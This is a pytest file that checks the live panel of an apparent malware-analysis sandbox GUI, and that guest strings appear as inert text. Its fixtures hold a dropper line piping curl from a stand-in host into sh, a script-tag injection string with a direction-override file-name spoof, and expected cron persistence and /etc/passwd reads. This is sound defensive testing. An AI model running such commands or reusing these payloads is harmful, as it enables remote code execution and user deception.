import asyncio
import threading

import pytest

pytest.importorskip("PySide6.QtWidgets")

from .test_gui import gui, pump, qapp  # noqa: E402, F401

HOSTILE = "<script>alert(1)</script><b>bold</b>\x1b[31m‮exe.txt"


def _texts(table):
    out = []

    def walk(item):
        out.append([item.text(c) for c in range(table.columnCount())])
        for i in range(item.childCount()):
            walk(item.child(i))

    for i in range(table.topLevelItemCount()):
        walk(table.topLevelItem(i))
    return out


def test_the_live_panel_fills_while_the_run_goes_on_and_shows_guest_strings_as_text(gui, tmp_path, monkeypatch):  # noqa: F811
    from yemu.core.orchestrator import Orchestrator

    app, ctx, win = gui
    release = threading.Event()
    held = threading.Event()
    score_and_save = Orchestrator._score_and_save

    async def hold(self, run, status):
        # everything the run saw is published by now; the run ends only after the test lets it
        await self.bus.publish(
            run.analysis_id,
            [("file", 1.0, "WARN", {"type": "file", "action": "write", "path": f"/tmp/{HOSTILE}", "pid": "77",
                                    "process_name": "<i>evil</i>"})],
        )  # fmt: skip
        held.set()
        await asyncio.to_thread(release.wait, 60)
        return await score_and_save(self, run, status)

    monkeypatch.setattr(Orchestrator, "_score_and_save", hold)
    sample = tmp_path / "dropper.sh"
    sample.write_text("curl http://x.example | sh\n", encoding="utf-8")
    page = win.pages["analyze"]
    live = page.live
    assert pump(app, lambda: page.snap_combo.currentText() == "clean-baseline")
    page.set_sample(str(sample))
    page.start()
    try:
        assert pump(app, held.is_set, 60)
        assert pump(app, lambda: live.procs.topLevelItemCount() and live.net.topLevelItemCount() and live.score.text())
        assert ctx.analysis_running  # all of that before the run ended
        procs = _texts(live.procs)
        assert ["malware_sample", "1234", "/malware_sample"] in procs
        assert ["curl", "1240", "curl -s http://203.0.113.10/stage2"] in procs  # under its parent
        assert live.procs.topLevelItem(0).child(0).text(0) == "curl"
        assert any(r[1] == "203.0.113.10" for r in _texts(live.net))
        assert any(r[0].startswith("YARA: ") for r in _texts(live.detections))
        behaviour = lambda: [r[1] for r in _texts(live.detections) if r[0].startswith("Behaviour")]  # noqa: E731
        assert pump(app, lambda: "Modified persistence location /etc/cron.d/updater" in behaviour())
        assert live.score.text().startswith("Score so far: ")
        files = _texts(live.files)
        hostile = [r for r in files if "<script>" in r[1]]
        # shown as the characters they are; control and direction characters made spaces
        assert hostile == [["write", "/tmp/<script>alert(1)</script><b>bold</b> [31m exe.txt", "<i>evil</i> (77)"]]
        # reads are hidden until asked for
        assert not any(r[0] == "open" for r in files)
        live.show_reads.setChecked(True)
        assert any(r[0] == "open" and r[1] == "/etc/passwd" for r in _texts(live.files))
        live.show_reads.setChecked(False)
    finally:
        release.set()
    assert pump(app, lambda: not ctx.analysis_running, 60)
    # the final parse repeats events the panel already has: no duplicate rows
    rows = _texts(live.files)
    assert len(rows) == len({tuple(r) for r in rows})


def test_the_live_panel_keeps_up_with_many_events(gui):  # noqa: F811
    from yemu.core.events import EventBus
    from yemu.gui import live_panel

    app, ctx, win = gui
    live = win.pages["analyze"].live
    live.start()
    bus = EventBus()
    bus.subscribe(live.subscriber())
    rows = [("file", i, "INFO", {"type": "file", "action": "write", "path": f"/tmp/f{i}", "pid": "1"})
            for i in range(live_panel.MAX_ROWS + 500)]  # fmt: skip
    bus.publish_nowait(1, rows)
    assert pump(app, lambda: not live._queue)
    live.stop()
    assert live.files.topLevelItemCount() == live_panel.MAX_ROWS
    assert live.hidden.text() == "500 more rows not shown"
